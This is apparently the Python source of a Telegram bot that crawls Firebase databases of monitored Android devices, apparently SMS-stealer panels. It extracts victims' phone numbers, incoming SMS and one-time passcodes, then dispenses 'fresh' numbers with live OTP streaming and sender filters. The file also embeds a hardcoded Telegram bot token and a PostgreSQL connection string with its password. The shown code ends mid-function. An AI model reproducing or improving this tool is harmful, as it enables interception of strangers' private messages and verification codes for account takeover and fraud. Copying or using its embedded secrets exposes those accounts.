#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Fresh Number & Real-Time OTP Pro V4 (@sheiin_coupoonBot)
========================================================
Upgraded with:
1. Standardized Interactive Telegram UI (inline style buttons, live radar, smooth card edits)
2. Multi-Root & Multi-Subpath Firebase Discovery (clients/devices/users + url|||key + ?s= base64)
3. Custom Sender & Message Filter Engine (Exclude OR Match Only, presets, 1-line or guided setup)
4. Concurrent Batch Prewarmer (<50ms instant number dispensing) + Multi-Stream OTP Watcher
5. Neon PostgreSQL Persistence + Admin Lock + Render Web Service Health Server
"""

import os
import re
import io
import html
import json
import time
import base64
import asyncio
import logging
import threading
from datetime import datetime
from typing import Any, Dict, List, Optional, Set, Tuple

import aiohttp
import telebot
from telebot import types
from telebot.apihelper import ApiTelegramException

# ─── CONFIG ──────────────────────────────────────────────────────────────────
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))

BOT_TOKEN = os.getenv(
    "BOT_TOKEN",
    os.getenv("TELEGRAM_BOT_TOKEN", "8642694135:AAGQVebkZ0MqrWtCexkdyOg-0Ax17QMCIbM")
).strip()
ADMIN_USER_ID = int(os.getenv("ADMIN_ID", os.getenv("ADMIN_USER_ID", "7837935671")))
DATABASE_URL = os.getenv(
    "DATABASE_URL",
    "postgresql://neondb_owner:npg_50dXhxLRAWlk@ep-broad-dream-biz67ihq-pooler.c-5.ap-southeast-1.aws.neon.tech/neondb?sslmode=require"
).strip()

STORE_FILE = os.path.join(SCRIPT_DIR, "fresh_store.json")
PANELS_FILE = os.path.join(SCRIPT_DIR, "panels.txt")
DEVS_FILE = os.path.join(SCRIPT_DIR, "devs.json")
USED_NUMBERS_FILE = os.path.join(SCRIPT_DIR, "used_fresh_numbers.txt")
BIGBON_STATE_FILE = os.path.join(SCRIPT_DIR, "bigbon_toggle.json")

if not BOT_TOKEN:
    raise RuntimeError("BOT_TOKEN / TELEGRAM_BOT_TOKEN missing!")

# ─── LOGGING ─────────────────────────────────────────────────────────────────
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s"
)
logger = logging.getLogger("FreshOTPPro")

bot = telebot.TeleBot(BOT_TOKEN)

# ─── REGEX & CONSTANTS ───────────────────────────────────────────────────────
PHONE_RE = re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b")
OTP_RE = re.compile(r"\b(\d{4,8})\b")
SEVEN_DIGIT_RE = re.compile(r"\b\d{7}\b")
BGCITY_KEYWORDS = ("bgcity", "bigcity", "big city", "bigbon", "big bon")
CARRIER_PHONE_RE = re.compile(
    r"(?:jio(?:\s*number|\s*no)?|airtel(?:\s*number|\s*no)?|mobile(?:\s*number|\s*no)?|number|recharge(?:\s*on|\s*for)?|for|on|quota\s*on)\s*[:\-]?\s*([6-9]\d{9})\b",
    re.I
)
PHONE_PATTERNS_WEIGHTED = [
    (re.compile(r"(?:phone|mobile|number|mob|no)[\s:]*(?:\+?91[\s-]?)?([6-9]\d{9})", re.I), 15),
    (re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b"), 10),
    (re.compile(r"[^0-9]([6-9]\d{9})[^0-9]"), 5),
]
OTP_EXTRACT_PATTERNS = [
    re.compile(r"(?:otp|code|pin|verification|passcode|key)[^\d]{0,20}(\d{4,8})", re.I),
    re.compile(r"\b(\d{4,8})\b"),
]

ROOT_KEYS = ["clients", "devices", "users", "Clients", "Devices", "client", "device", "phones", "mobiles"]
SMS_SUBPATHS = ["messages", "sms", "inbox", "Sms", "SMS", "callLogs", "calls", "notifications", "receivedSms", "smsList"]
ONLINE_STATUS_FIELDS = ("status", "online", "isOnline", "connected", "active")
ONLINE_TRUE_VALUES = {"true", "1", "online", "connected", "active", "yes"}

# ─── GLOBAL STATE ────────────────────────────────────────────────────────────
STORE: Dict[str, Any] = {
    "panels": [],                  # list of "https://xxx.firebaseio.com/" or "url|||auth_key"
    "bigbon_filter": False,        # built-in 7-digit BGCity/Bigbon exclude toggle
    "custom_filters": [],          # list of {"id","name","sender","msg","mode","is_regex","enabled"}
    "prewarm_target": 15,          # buffer size for <50ms instant dispense
    "concurrency": 250,            # async concurrency limit
    "max_devs_per_panel": 120,     # inspect up to N devices per panel
    "recency_hours": 72,           # lookback window in hours
    "online_only": False,          # require <60m online heartbeat if True
    "multi_stream": True,          # allow concurrent live OTP streams
    "auto_prewarm": True,          # keep background prewarmer active
    "last_chat_id": None,
}

DATA_LOCK = threading.RLock()
STORE_SAVE_LOCK = threading.Lock()
LIVE_LOCK = threading.Lock()

USED_NUMBERS: Set[str] = set()
CLAIMED_POOL: List[Dict[str, Any]] = []   # newest first
RANKED_DEVICES: List[Dict[str, Any]] = []
PREWARMED_QUEUE: List[Dict[str, Any]] = []

PANEL_SUBPATH_CACHE: Dict[str, str] = {}  # base -> sms_subpath
TARGET_REGISTRY: Dict[str, Dict[str, Any]] = {}
TARGET_SEQ = 100

IS_SCANNING = False
LAST_SCAN_TIME = 0.0
LAST_SCAN_DURATION = 0.0
CURRENT_CHAT_ID: Optional[int] = None
LIVE_MSG_ID: Optional[int] = None
LIVE_QUEUE: List[str] = []

ACTIVE_STREAMS: Dict[str, Dict[str, Any]] = {}  # tid -> {"task", "target", "started_at", "hits"}
ENGINE_LOOP: Optional[asyncio.AbstractEventLoop] = None
ENGINE_THREAD: Optional[threading.Thread] = None
ENGINE_INSTANCE: Optional["FreshEngine"] = None

STATS = {
    "dispensed": 0,
    "live_otps": 0,
    "live_sms": 0,
    "filtered_out": 0,
    "filter_hits": 0,
    "prewarmed_total": 0,
    "scans_completed": 0,
}

_states: Dict[int, dict] = {}
_state_lock = threading.Lock()


def set_state(uid: int, **data):
    with _state_lock:
        _states[uid] = data


def get_state(uid: int) -> dict:
    with _state_lock:
        return dict(_states.get(uid, {}))


def pop_state(uid: int) -> Optional[dict]:
    with _state_lock:
        return _states.pop(uid, None)


def ib(text: str, callback_data: Optional[str] = None, style: Optional[str] = None, url: Optional[str] = None):
    kwargs: Dict[str, Any] = {}
    if callback_data is not None:
        kwargs["callback_data"] = callback_data
    if style is not None:
        kwargs["style"] = style
    if url is not None:
        kwargs["url"] = url
    return types.InlineKeyboardButton(text=text, **kwargs)


def add_to_queue(msg: str):
    logger.info(msg)
    with LIVE_LOCK:
        LIVE_QUEUE.append(msg)
        if len(LIVE_QUEUE) > 25:
            LIVE_QUEUE.pop(0)


# ─── TELEGRAM SAFE SENDERS ───────────────────────────────────────────────────
def safe_send_message(chat_id, text, **kwargs):
    for attempt in range(2):
        try:
            return bot.send_message(chat_id, text, **kwargs)
        except ApiTelegramException as e:
            if getattr(e, "error_code", None) == 429:
                retry = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 3)
                logger.warning(f"429 Rate Limit on send_message: wait {retry}s")
                if retry <= 6 and attempt == 0:
                    time.sleep(retry + 0.5)
                    continue
            if "can't parse entities" in str(e).lower() and kwargs.get("parse_mode"):
                clean_kwargs = dict(kwargs)
                clean_kwargs.pop("parse_mode", None)
                plain = re.sub(r"<[^>]+>", "", text)
                try:
                    return bot.send_message(chat_id, plain, **clean_kwargs)
                except Exception:
                    pass
            logger.error(f"Telegram send_message failed: {e}")
            break
        except Exception as ex:
            logger.error(f"Unexpected send_message error: {ex}")
            break
    return None


def safe_edit_or_send(chat_id, message_id, text, reply_markup=None, parse_mode="HTML"):
    if message_id:
        try:
            return bot.edit_message_text(
                text, chat_id, message_id,
                parse_mode=parse_mode,
                reply_markup=reply_markup
            )
        except ApiTelegramException as e:
            if "message is not modified" in str(e).lower():
                return None
            if getattr(e, "error_code", None) == 429:
                retry = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 3)
                if retry <= 5:
                    time.sleep(retry + 0.5)
                    try:
                        return bot.edit_message_text(
                            text, chat_id, message_id,
                            parse_mode=parse_mode,
                            reply_markup=reply_markup
                        )
                    except Exception:
                        pass
            logger.debug(f"edit_message_text fallback: {e}")
        except Exception as ex:
            logger.debug(f"edit_message_text exception: {ex}")
    return safe_send_message(chat_id, text, parse_mode=parse_mode, reply_markup=reply_markup)


# ─── PARSERS & HELPERS ───────────────────────────────────────────────────────
def clean_phone(val: Any) -> Optional[str]:
    if not val:
        return None
    s = str(val).strip()
    m = PHONE_RE.search(s)
    if m:
        return m.group(1)
    digits = re.sub(r"\D", "", s)
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    if len(digits) == 12 and digits.startswith("91") and digits[2] in "6789":
        return digits[2:]
    if len(digits) == 11 and digits.startswith("0") and digits[1] in "6789":
        return digits[1:]
    return None


def extract_otp(text: str) -> Optional[str]:
    if not text:
        return None
    for rx in OTP_EXTRACT_PATTERNS:
        m = rx.search(text)
        if m:
            return m.group(1)
    return None


def format_msg_time(ts_ms: float) -> Tuple[str, str]:
    if not ts_ms or ts_ms <= 0:
        return "Unknown", "N/A"
    now_ms = time.time() * 1000
    diff_sec = max(0.0, (now_ms - ts_ms) / 1000.0)
    if diff_sec < 60:
        rel = f"{int(diff_sec)}s ago"
    elif diff_sec < 3600:
        rel = f"{diff_sec / 60.0:.1f}m ago"
    elif diff_sec < 86400:
        rel = f"{diff_sec / 3600.0:.1f}h ago"
    else:
        rel = f"{diff_sec / 86400.0:.1f}d ago"
    exact = time.strftime("%I:%M:%S %p", time.localtime(ts_ms / 1000.0))
    return rel, exact


def _parse_panel_entry(entry: str) -> Tuple[str, str]:
    raw = (entry or "").strip()
    if "|||" in raw:
        u, k = raw.split("|||", 1)
        return u.strip().rstrip("/"), k.strip()
    return raw.rstrip("/"), ""


def _fb_url(base: str, path: str, key: str = "", query: str = "") -> str:
    url = f"{base.rstrip('/')}/{path.lstrip('/')}"
    params = []
    if query:
        params.append(query.lstrip("?&"))
    if key:
        params.append(f"auth={key}")
    if params:
        url += "?" + "&".join(params)
    return url


def extract_firebase_entries(raw_text: str) -> List[str]:
    if not raw_text:
        return []
    found = []
    seen_bases = set()

    for line in raw_text.splitlines():
        l = line.strip()
        if not l or l.startswith("#"):
            continue
        if "|||" in l:
            u_part, k_part = l.split("|||", 1)
            m = re.search(
                r"([a-zA-Z0-9][-a-zA-Z0-9_.]*?(?:\.firebaseio\.com|\.firebasedatabase\.app))",
                u_part, re.I
            )
            if m:
                base = f"https://{m.group(1).lower()}/"
                entry = f"{base}|||{k_part.strip()}" if k_part.strip() else base
                if base not in seen_bases:
                    seen_bases.add(base)
                    found.append(entry)
                continue

        if "?s=" in l or "&s=" in l:
            try:
                sep = "?s=" if "?s=" in l else "&s="
                s = l.split(sep, 1)[1].split("&")[0]
                s += "=" * ((4 - len(s) % 4) % 4)
                dec = base64.b64decode(s).decode("utf-8", errors="ignore").split("|")[0].strip().lower()
                m = re.search(
                    r"([a-zA-Z0-9][-a-zA-Z0-9_.]*?(?:\.firebaseio\.com|\.firebasedatabase\.app))",
                    dec, re.I
                )
                if m:
                    base = f"https://{m.group(1).lower()}/"
                    if base not in seen_bases:
                        seen_bases.add(base)
                        found.append(base)
            except Exception:
                pass

    pattern = re.compile(
        r"(?:https?://)?([a-zA-Z0-9][-a-zA-Z0-9_.]*?(?:\.firebaseio\.com|\.firebasedatabase\.app))(?::\d+)?(?:[/?#\s\"'';,><)\]}]|$)",
        re.I
    )
    for host in pattern.findall(raw_text):
        h = host.strip().lower()
        if h.endswith(".firebaseio.com") or h.endswith(".firebasedatabase.app"):
            base = f"https://{h}/"
            if base not in seen_bases:
                seen_bases.add(base)
                found.append(base)

    return found


def _add_panels_from_text(raw_text: str) -> Tuple[int, int, int]:
    entries = extract_firebase_entries(raw_text)
    if not entries:
        return 0, 0, 0

    with DATA_LOCK:
        existing_bases = {_parse_panel_entry(p)[0].lower() for p in STORE["panels"]}
        added = 0
        dupes = 0
        for e in entries:
            base = _parse_panel_entry(e)[0].lower()
            if base not in existing_bases:
                STORE["panels"].append(e)
                existing_bases.add(base)
                added += 1
            else:
                dupes += 1

    if added > 0:
        save_store()
        _sync_panels_txt_file()
    return added, dupes, len(entries)


def _sync_panels_txt_file():
    try:
        with DATA_LOCK:
            panels = list(STORE.get("panels", []))
        with open(PANELS_FILE, "w", encoding="utf-8") as f:
            for p in panels:
                f.write(p + "\n")
    except Exception:
        pass


def get_msg_timestamp_ms(m: dict, mid: str) -> float:
    dt_str = str(m.get("dateTime", "") or m.get("datetime", "")).strip()
    if dt_str:
        clean_dt = dt_str.replace(" | ", " ").strip().upper()
        for fmt in ("%d-%m-%Y %I:%M %p", "%d-%m-%Y %I:%M:%S %p", "%d/%m/%Y %I:%M %p", "%Y-%m-%d %H:%M:%S"):
            try:
                dt = datetime.strptime(clean_dt, fmt)
                return dt.timestamp() * 1000.0
            except Exception:
                pass

    for k in ("timestamp", "time", "date"):
        val = m.get(k)
        if isinstance(val, (int, float)) and val > 0:
            return float(val * 1000 if val < 10000000000 else val)
        if isinstance(val, str) and val.isdigit():
            iv = int(val)
            return float(iv * 1000 if iv < 10000000000 else iv)

    if mid and str(mid).isdigit():
        iv = int(mid)
        if iv > 1000000000:
            return float(iv * 1000 if iv < 10000000000 else iv)
    return 0.0


def _is_online(dev: dict) -> bool:
    if not isinstance(dev, dict):
        return False
    for field in ONLINE_STATUS_FIELDS:
        raw = dev.get(field)
        if raw is None:
            continue
        if isinstance(raw, bool):
            return raw
        if isinstance(raw, int):
            return raw == 1
        if str(raw).lower().strip() in ONLINE_TRUE_VALUES:
            return True
    return False


def extract_phone_from_client_dict(dev: dict) -> Optional[str]:
    if not isinstance(dev, dict):
        return None
    for k in ("phoneNumber", "phone", "mobile", "mobNo", "mob_no", "number", "msisdn", "subId"):
        p = clean_phone(dev.get(k))
        if p:
            return p
    sims = dev.get("sims")
    if isinstance(sims, list):
        for s in sims[:2]:
            if isinstance(s, dict):
                for k in ("phoneNumber", "number", "phone", "mobile", "mobNo"):
                    p = clean_phone(s.get(k))
                    if p:
                        return p
    elif isinstance(sims, dict):
        for s in list(sims.values())[:2]:
            if isinstance(s, dict):
                for k in ("phoneNumber", "number", "phone", "mobile", "mobNo"):
                    p = clean_phone(s.get(k))
                    if p:
                        return p
    return None


def extract_phone_from_messages(msgs_data) -> Optional[str]:
    counts: Dict[str, int] = {}
    items = msgs_data.values() if isinstance(msgs_data, dict) else (msgs_data if isinstance(msgs_data, list) else [])
    for msg in items:
        if not isinstance(msg, dict):
            continue
        recv = clean_phone(msg.get("receivedOn"))
        if recv:
            counts[recv] = counts.get(recv, 0) + 25
        text = str(msg.get("body") or msg.get("message") or msg.get("text") or msg.get("content") or "")
        cm = CARRIER_PHONE_RE.search(text)
        if cm:
            cp = clean_phone(cm.group(1))
            if cp:
                counts[cp] = counts.get(cp, 0) + 20
        for pat, score in PHONE_PATTERNS_WEIGHTED:
            for num in pat.findall(text):
                p = clean_phone(num)
                if p:
                    counts[p] = counts.get(p, 0) + score
    if not counts:
        return None
    return max(counts, key=counts.__getitem__)


# ─── FILTER ENGINE (SENDER + MESSAGE CUSTOM RULES + BIGBON) ───────────────────
def message_has_bgcity_7digit_otp(m: dict) -> bool:
    if not isinstance(m, dict):
        return False
    body = str(m.get("message") or m.get("body") or m.get("text") or m.get("content") or "").strip()
    sender = str(m.get("sender") or m.get("from") or m.get("address") or "").strip()
    comb = (sender + " " + body).lower()
    if any(kw in comb for kw in BGCITY_KEYWORDS):
        if SEVEN_DIGIT_RE.search(body):
            return True
        otp = extract_otp(body)
        if otp and len(otp) == 7 and otp.isdigit():
            return True
    return False


def _match_field_pattern(pattern_str: str, value: str, is_regex: bool = False) -> bool:
    """
    Matches `value` against `pattern_str`:
      - empty or '*'/'any'/'all' -> True (wildcard)
      - 're:<expr>' or is_regex=True -> regex search (re.I)
      - comma or '|' separated keywords -> True if ANY token matches substring (case-insensitive)
    """
    pat = (pattern_str or "").strip()
    if not pat or pat.lower() in ("*", "any", "all"):
        return True

    target = value or ""
    if pat.lower().startswith("re:"):
        is_regex = True
        pat = pat[3:].strip()
        if not pat:
            return True

    if is_regex:
        try:
            return bool(re.search(pat, target, re.I))
        except re.error:
            return pat.lower() in target.lower()

    tokens = [t.strip().lower() for t in re.split(r"[,|]", pat) if t.strip()]
    if not tokens:
        return True
    t_low = target.lower()
    return any(tok in t_low for tok in tokens)


def parse_messages_list(msgs_raw) -> List[Tuple[float, str, str, str, dict]]:
    """Normalizes Firebase messages dict/list into sorted (newest-first) tuples: (ts_ms, mid, sender, body, raw_dict)."""
    items: List[Tuple[float, str, str, str, dict]] = []
    if isinstance(msgs_raw, dict):
        iterable = msgs_raw.items()
    elif isinstance(msgs_raw, list):
        iterable = [(str(idx), v) for idx, v in enumerate(msgs_raw) if v is not None]
    else:
        return items

    for mid, m in iterable:
        if not isinstance(m, dict):
            continue
        sender = str(m.get("sender") or m.get("from") or m.get("address") or "UNKNOWN").strip()
        body = str(m.get("message") or m.get("body") or m.get("text") or m.get("content") or "").strip()
        ts_ms = get_msg_timestamp_ms(m, str(mid))
        items.append((ts_ms, str(mid), sender, body, m))

    items.sort(key=lambda x: x[0], reverse=True)
    return items


def evaluate_device_filters(
    parsed_msgs: List[Tuple[float, str, str, str, dict]],
    bigbon_active: Optional[bool] = None,
    custom_filters: Optional[List[dict]] = None
) -> Tuple[bool, str]:
    """
    Returns (passed: bool, reason: str).
    - bigbon_active: excludes numbers having 7-digit BGCity/Bigbon OTP.
    - custom_filters:
        - mode == 'exclude': REJECTS device if ANY message matches both rule.sender and rule.msg.
        - mode == 'only': REJECTS device if NO message matches both rule.sender and rule.msg.
    """
    if bigbon_active is None:
        bigbon_active = bool(STORE.get("bigbon_filter", False))
    if custom_filters is None:
        with DATA_LOCK:
            custom_filters = [dict(r) for r in STORE.get("custom_filters", []) if r.get("enabled", True)]
    else:
        custom_filters = [r for r in custom_filters if r.get("enabled", True)]

    if bigbon_active:
        for _, _, _, _, m in parsed_msgs:
            if message_has_bgcity_7digit_otp(m):
                return False, "Bigbon 7D BGCity Exclude"

    for rule in custom_filters:
        r_sender = rule.get("sender", "*")
        r_msg = rule.get("msg", "*")
        r_mode = rule.get("mode", "exclude")
        r_regex = bool(rule.get("is_regex", False))
        r_name = rule.get("name") or f"{r_sender} | {r_msg}"

        matched = False
        for _, _, sender, body, _ in parsed_msgs:
            if _match_field_pattern(r_sender, sender, r_regex) and _match_field_pattern(r_msg, body, r_regex):
                matched = True
                break

        if r_mode == "exclude" and matched:
            return False, f"Excluded: {r_name}"
        if r_mode == "only" and not matched:
            return False, f"Missing Match: {r_name}"

    return True, "PASS"


def get_active_filters_summary() -> str:
    bb_on = STORE.get("bigbon_filter", False)
    with DATA_LOCK:
        active_rules = [r for r in STORE.get("custom_filters", []) if r.get("enabled", True)]
    parts = []
    if bb_on:
        parts.append("🎯 Bigbon 7D Exclude")
    for r in active_rules[:3]:
        icon = "🚫" if r.get("mode", "exclude") == "exclude" else "✅"
        parts.append(f"{icon} {html.escape(r.get('name', 'Rule'))}")
    if len(active_rules) > 3:
        parts.append(f"+{len(active_rules) - 3} more")
    return ", ".join(parts) if parts else "None (All Pass)"


# ─── NEON POSTGRESQL + LOCAL PERSISTENCE ─────────────────────────────────────
def get_db_connection():
    if not DATABASE_URL:
        return None
    try:
        import psycopg2
        return psycopg2.connect(DATABASE_URL)
    except Exception as e:
        logger.debug(f"PostgreSQL connect error: {e}")
        return None


def init_db():
    conn = get_db_connection()
    if not conn:
        logger.warning("⚠️ PostgreSQL unavailable, using local JSON fallback.")
        return
    try:
        with conn.cursor() as cur:
            cur.execute("""
                CREATE TABLE IF NOT EXISTS fresh_bot_store (
                    id VARCHAR(50) PRIMARY KEY,
                    data JSONB NOT NULL,
                    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_claimed_pool (
                    phone VARCHAR(20) PRIMARY KEY,
                    cid TEXT DEFAULT '',
                    panel TEXT DEFAULT '',
                    badge TEXT DEFAULT '',
                    battery TEXT DEFAULT 'N/A',
                    model TEXT DEFAULT 'Unknown Android',
                    claimed_at DOUBLE PRECISION DEFAULT 0,
                    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_used_numbers (
                    phone VARCHAR(20) PRIMARY KEY,
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
            """)
        conn.commit()
        logger.info("✅ Neon PostgreSQL tables verified for Fresh Number & OTP Pro.")
    except Exception as e:
        logger.error(f"Database init error: {e}")
    finally:
        conn.close()


def _import_legacy_local_files():
    changed = False
    with DATA_LOCK:
        if not STORE["panels"] and os.path.exists(PANELS_FILE):
            try:
                with open(PANELS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                    added, _, _ = _add_panels_from_text(f.read())
                if added > 0:
                    changed = True
            except Exception:
                pass

        if not STORE.get("bigbon_filter") and os.path.exists(BIGBON_STATE_FILE):
            try:
                with open(BIGBON_STATE_FILE, "r", encoding="utf-8") as f:
                    bdata = json.load(f)
                    if bdata.get("bigbon_filter_active"):
                        STORE["bigbon_filter"] = True
                        changed = True
            except Exception:
                pass

        if os.path.exists(USED_NUMBERS_FILE):
            try:
                with open(USED_NUMBERS_FILE, "r", encoding="utf-8") as f:
                    for line in f:
                        p = clean_phone(line.strip())
                        if p:
                            USED_NUMBERS.add(p)
            except Exception:
                pass

    if changed:
        save_store()


def load_store():
    global CURRENT_CHAT_ID, CLAIMED_POOL, USED_NUMBERS
    loaded_from_db = False
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("SELECT data FROM fresh_bot_store WHERE id = 'fresh_main_store';")
                row = cur.fetchone()
                if row and row[0]:
                    data = row[0]
                    with DATA_LOCK:
                        for k, v in data.items():
                            if k in STORE:
                                STORE[k] = v
                    if STORE.get("last_chat_id") and not CURRENT_CHAT_ID:
                        CURRENT_CHAT_ID = STORE.get("last_chat_id")
                    loaded_from_db = True

                cur.execute("SELECT phone FROM fresh_used_numbers;")
                used_rows = cur.fetchall()
                with DATA_LOCK:
                    for ur in used_rows:
                        if ur[0]:
                            USED_NUMBERS.add(ur[0])

                cur.execute("""
                    SELECT phone, cid, panel, badge, battery, model, claimed_at
                    FROM fresh_claimed_pool
                    ORDER BY claimed_at DESC
                    LIMIT 30;
                """)
                crows = cur.fetchall()
                with DATA_LOCK:
                    CLAIMED_POOL = []
                    for r in crows:
                        CLAIMED_POOL.append({
                            "phone": r[0],
                            "cid": r[1] or "",
                            "panel": r[2] or "",
                            "claimed_at": float(r[6] or time.time()),
                            "vitality": {
                                "badge": r[3] or "🟢 Active",
                                "battery": r[4] or "N/A",
                                "model": r[5] or "Unknown Android",
                                "online": True,
                                "last_ts": 0,
                                "msg_count": 0,
                            },
                        })
            logger.info(
                f"✅ Loaded Fresh OTP DB: {len(STORE['panels'])} panels, "
                f"{len(STORE['custom_filters'])} custom filters, "
                f"{len(CLAIMED_POOL)} claimed, {len(USED_NUMBERS)} used."
            )
        except Exception as e:
            logger.error(f"Error loading DB: {e}")
        finally:
            if not conn.closed:
                conn.close()

    if not loaded_from_db and os.path.exists(STORE_FILE):
        try:
            with open(STORE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            with DATA_LOCK:
                for k, v in data.items():
                    if k in STORE:
                        STORE[k] = v
                for c in data.get("claimed_pool", []):
                    if isinstance(c, dict) and c.get("phone"):
                        CLAIMED_POOL.append(c)
            if STORE.get("last_chat_id") and not CURRENT_CHAT_ID:
                CURRENT_CHAT_ID = STORE.get("last_chat_id")
        except Exception:
            pass

    _import_legacy_local_files()


def save_store():
    with STORE_SAVE_LOCK:
        with DATA_LOCK:
            data = dict(STORE)
            data["panels"] = list(STORE.get("panels", []))
            data["custom_filters"] = [dict(r) for r in STORE.get("custom_filters", [])]
            claimed_snap = list(CLAIMED_POOL[:30])

        conn = get_db_connection()
        if conn:
            try:
                with conn.cursor() as cur:
                    cur.execute("""
                        INSERT INTO fresh_bot_store (id, data, updated_at)
                        VALUES ('fresh_main_store', %s, CURRENT_TIMESTAMP)
                        ON CONFLICT (id) DO UPDATE SET data = EXCLUDED.data, updated_at = CURRENT_TIMESTAMP;
                    """, [json.dumps(data)])
                conn.commit()
            except Exception as e:
                logger.error(f"Error saving store to Postgres: {e}")
            finally:
                conn.close()

        try:
            local_dump = dict(data)
            local_dump["claimed_pool"] = claimed_snap
            with open(STORE_FILE, "w", encoding="utf-8") as f:
                json.dump(local_dump, f, indent=2)
        except Exception:
            pass


def persist_used_number(phone: str):
    if not phone:
        return
    with DATA_LOCK:
        already = phone in USED_NUMBERS
        USED_NUMBERS.add(phone)
    if already:
        return

    try:
        with open(USED_NUMBERS_FILE, "a", encoding="utf-8") as f:
            f.write(f"{phone}\n")
    except Exception:
        pass

    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("""
                    INSERT INTO fresh_used_numbers (phone)
                    VALUES (%s)
                    ON CONFLICT (phone) DO NOTHING;
                """, [phone])
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def persist_claimed_entry(entry: Dict[str, Any]):
    phone = entry.get("phone", "")
    if not phone:
        return
    with DATA_LOCK:
        global CLAIMED_POOL
        CLAIMED_POOL = [c for c in CLAIMED_POOL if c.get("phone") != phone]
        CLAIMED_POOL.insert(0, entry)
        if len(CLAIMED_POOL) > 30:
            CLAIMED_POOL = CLAIMED_POOL[:30]

    v = entry.get("vitality", {})
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("""
                    INSERT INTO fresh_claimed_pool (phone, cid, panel, badge, battery, model, claimed_at, updated_at)
                    VALUES (%s, %s, %s, %s, %s, %s, %s, CURRENT_TIMESTAMP)
                    ON CONFLICT (phone) DO UPDATE SET
                        cid = EXCLUDED.cid,
                        panel = EXCLUDED.panel,
                        badge = EXCLUDED.badge,
                        battery = EXCLUDED.battery,
                        model = EXCLUDED.model,
                        claimed_at = EXCLUDED.claimed_at,
                        updated_at = CURRENT_TIMESTAMP;
                """, [
                    phone,
                    str(entry.get("cid", "")),
                    str(entry.get("panel", "")),
                    str(v.get("badge", "🟢 Active")),
                    str(v.get("battery", "N/A")),
                    str(v.get("model", "Unknown Android")),
                    float(entry.get("claimed_at", time.time())),
                ])
            conn.commit()
        except Exception as e:
            logger.debug(f"DB claimed save error: {e}")
        finally:
            conn.close()
    save_store()


def clear_used_numbers_db():
    with DATA_LOCK:
        USED_NUMBERS.clear()
    try:
        with open(USED_NUMBERS_FILE, "w", encoding="utf-8") as f:
            f.write("")
    except Exception:
        pass
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("TRUNCATE TABLE fresh_used_numbers;")
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def register_target(target: Dict[str, Any]) -> str:
    global TARGET_SEQ
    with DATA_LOCK:
        TARGET_SEQ += 1
        tid = f"r{TARGET_SEQ}"
        TARGET_REGISTRY[tid] = target
        if len(TARGET_REGISTRY) > 1500:
            for k in list(TARGET_REGISTRY.keys())[:500]:
                TARGET_REGISTRY.pop(k, None)
    return tid


# ─── ASYNC FIREBASE & PREWARMER ENGINE ───────────────────────────────────────
class FreshEngine:
    def __init__(self):
        self.session: Optional[aiohttp.ClientSession] = None

    async def get_session(self) -> aiohttp.ClientSession:
        if self.session is None or self.session.closed:
            connector = aiohttp.TCPConnector(limit=500, limit_per_host=40, enable_cleanup_closed=True, ssl=False)
            self.session = aiohttp.ClientSession(connector=connector, timeout=aiohttp.ClientTimeout(total=5.0))
        return self.session

    async def _fb_get_json(self, url: str, timeout_sec: float = 3.0) -> Tuple[int, Any]:
        s = await self.get_session()
        try:
            async with s.get(url, timeout=timeout_sec) as r:
                if r.status == 200:
                    return 200, await r.json(content_type=None)
                return r.status, None
        except Exception:
            return 0, None

    async def _detect_sms_subpath_and_messages(
        self, base: str, key: str, cid: str, hint: Optional[str] = None
    ) -> Tuple[str, Any]:
        subpaths = [hint] + [sp for sp in SMS_SUBPATHS if sp != hint] if hint else list(SMS_SUBPATHS)
        # Fast path: check top 3 subpaths first, fallback to remaining
        for sp in subpaths[:3]:
            st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 3.0)
            if st == 200 and isinstance(data, (dict, list)) and data:
                PANEL_SUBPATH_CACHE[base] = sp
                return sp, data
        for sp in subpaths[3:]:
            st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 2.5)
            if st == 200 and isinstance(data, (dict, list)) and data:
                PANEL_SUBPATH_CACHE[base] = sp
                return sp, data
        return hint or "messages", None

    async def _fetch_client_record(self, base: str, key: str, cid: str, root_hint: Optional[str] = None) -> Optional[dict]:
        roots = [root_hint] + [rk for rk in ROOT_KEYS[:3] if rk != root_hint] if root_hint else ROOT_KEYS[:3]
        for rk in roots:
            st, cdata = await self._fb_get_json(_fb_url(base, f"{rk}/{cid}.json", key), 2.2)
            if st == 200 and isinstance(cdata, dict) and cdata:
                return cdata
        return None

    def _build_vitality(self, parsed_msgs: List[Tuple[float, str, str, str, dict]], cdata: Optional[dict]) -> Dict[str, Any]:
        last_ts = parsed_msgs[0][0] if parsed_msgs else 0.0
        msg_count = len(parsed_msgs)
        battery = "N/A"
        model = "Unknown Android"
        client_online = False

        if isinstance(cdata, dict):
            b_lvl = cdata.get("battery") or cdata.get("batteryLevel") or cdata.get("batteryPercentage")
            if b_lvl is not None:
                battery = f"{b_lvl}%"
            m_name = cdata.get("model") or cdata.get("deviceModel") or cdata.get("manufacturer") or cdata.get("deviceName")
            if m_name:
                model = str(m_name).strip()[:35]
            client_online = _is_online(cdata)

        online = False
        badge = "🔴 Stale"
        if last_ts > 0:
            diff_sec = max(0.0, (time.time() * 1000.0 - last_ts) / 1000.0)
            if diff_sec <= 300:
                online = True
